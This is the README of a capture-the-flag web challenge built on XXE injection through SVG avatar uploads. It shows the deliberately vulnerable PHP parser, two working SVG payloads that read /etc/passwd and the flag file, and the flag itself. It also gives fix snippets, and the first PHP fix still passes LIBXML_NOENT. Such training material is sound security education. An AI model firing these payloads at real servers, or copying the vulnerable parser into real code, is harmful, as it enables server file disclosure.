# 🏢 Corporate Profile Generator - XXE Challenge

```
   ____                 ____                           
  / ___|___  _ __ _ __ / ___|  ___  ___ _   _ _ __ ___ 
 | |   / _ \| '__| '_ \\___ \ / _ \/ __| | | | '__/ _ \
 | |__| (_) | |  | |_) |___) |  __/ (__| |_| | | |  __/
  \____\___/|_|  | .__/|____/ \___|\___|\__,_|_|  \___|
                 |_|   Enterprise ID Solutions™
```

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | MEDIUM |
| **Category** | Web - XXE (XML External Entity) |
| **Points** | 200-300 (suggested) |
| **Author** | CTF Creator |
| **Flag** | `CTF{xml_p4rs3rs_ar3_ea5y_t0_br3ak}` |

---

## 🚀 Quick Start

### Using Docker
```bash
docker build -t corpsecure-ctf .
docker run -d -p 8080:80 --name id-generator corpsecure-ctf
```

Access the challenge at: **http://localhost:8080**

### Manual Setup (PHP)
```bash
php -S localhost:8080
```

---

## 📖 Challenge Scenario

> *Welcome to **CorpSecure™** - the enterprise leader in secure employee identification!*
>
> *Our platform allows HR departments to create professional ID cards for employees. 
> Simply upload a photo, enter the employee details, and generate a secure PDF ID card.*
>
> *We take security seriously - all HTML inputs are sanitized, XSS is impossible, 
> and SQL injection is a thing of the past!*
>
> *Note: We support SVG avatars for those who prefer vector graphics.*

---

## 🎯 How This Challenge Works

### What the Player Sees:
1. A professional corporate ID card generator
2. Form fields for employee name, ID, department, access level
3. **Avatar upload** supporting JPG, PNG, GIF, and **SVG**
4. Trust badges claiming "XSS Protected", "SQL Injection Safe"

### The Skill Required:

This challenge tests the player's ability to:

1. **Recognize that SVG is XML** - SVG files are parsed as XML, not just displayed as images

2. **Understand XXE attacks** - Know how to craft XML payloads with external entity declarations

3. **Read server files** - Use `file://` protocol handler to read local files

4. **Follow breadcrumbs** - Find hints in /etc/passwd pointing to the flag location

5. **Craft valid SVG payloads** - The XXE must be in a valid SVG structure

---

## 🔍 Vulnerability Deep Dive

### The Bug: XML Parser with External Entities Enabled

**Vulnerable Code in `generate.php`:**
```php
// VULNERABLE: External entity loading is enabled!
libxml_set_external_entity_loader(function ($public, $system, $context) {
    if (file_exists($system)) {
        return fopen($system, 'r');
    }
    return null;
});

$doc->substituteEntities = true;
$doc->loadXML($svgContent, LIBXML_NOENT | LIBXML_DTDLOAD);
```

**The Problem:**
- SVG files are parsed as XML
- External entities are NOT disabled
- `LIBXML_NOENT` causes entity substitution
- Arbitrary local files can be read via `file://` protocol

**The Fix (not implemented for CTF):**
```php
// SECURE: Disable external entities
libxml_disable_entity_loader(true);
$doc->loadXML($svgContent, LIBXML_NOENT);
```

---

## 🎮 Solution Walkthrough

### Step 1: Explore the Application
- Visit the site, observe it's an ID card generator
- Note the boastful security claims about HTML sanitization
- Notice that **SVG uploads are supported**

### Step 2: Recognize the Attack Vector
- SVG files are XML-based
- XML parsers can be vulnerable to XXE
- The server likely parses the SVG to render it

### Step 3: Craft Stage 1 XXE Payload (Read /etc/passwd)

Create a file called `exploit.svg`:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="0" y="20">&xxe;</text>
</svg>
```

### Step 4: Upload and Observe
- Upload `exploit.svg` as the avatar
- Generate the ID card
- The avatar area now displays the contents of `/etc/passwd`!

### Step 5: Find the Flag Location
In the `/etc/passwd` output, notice:
```
ctf_admin:x:1000:1000:CTF Admin - flag in /var/www/flag.txt:/home/ctf_admin:/bin/bash
```

### Step 6: Craft Stage 2 XXE Payload (Read Flag)

Create `exploit2.svg`:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///var/www/flag.txt">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="0" y="20">&xxe;</text>
</svg>
```

### Step 7: Victory!
The flag is displayed: `CTF{xml_p4rs3rs_ar3_ea5y_t0_br3ak}`

---

## 📚 Learning Objectives

After solving this challenge, players will understand:

1. **SVG is XML** - Image formats can contain executable/parseable content
2. **XXE vulnerabilities** - XML parsers can be dangerous if not secured
3. **Trust no file type** - Even "image" uploads can be attack vectors
4. **Defense in depth** - Securing HTML input doesn't secure XML parsing
5. **File disclosure** - XXE allows reading arbitrary server files

---

## 🛡️ The Fix

For educational purposes, here's how to properly secure XML parsing:

### PHP
```php
// Disable external entities globally
libxml_disable_entity_loader(true);

// Or use secure loading options
$doc->loadXML($content, LIBXML_NONET);
```

### Java
```java
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
factory.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
```

### Python
```python
from defusedxml import ElementTree
tree = ElementTree.parse(svg_file)  # Safe by default
```

---

## 🗂️ File Structure

```
MEDIUM/1/
├── index.php         # Main form page
├── generate.php      # Vulnerable SVG parser
├── style.css         # Corporate theme styles
├── app.js            # Frontend JavaScript
├── Dockerfile        # Container configuration
├── README.md         # This file
├── etc/
│   └── passwd        # Fake passwd with hint
└── var/
    └── www/
        └── flag.txt  # The flag file
```

---

## 🏷️ Tags

`web` `xxe` `xml` `svg` `file-read` `medium`
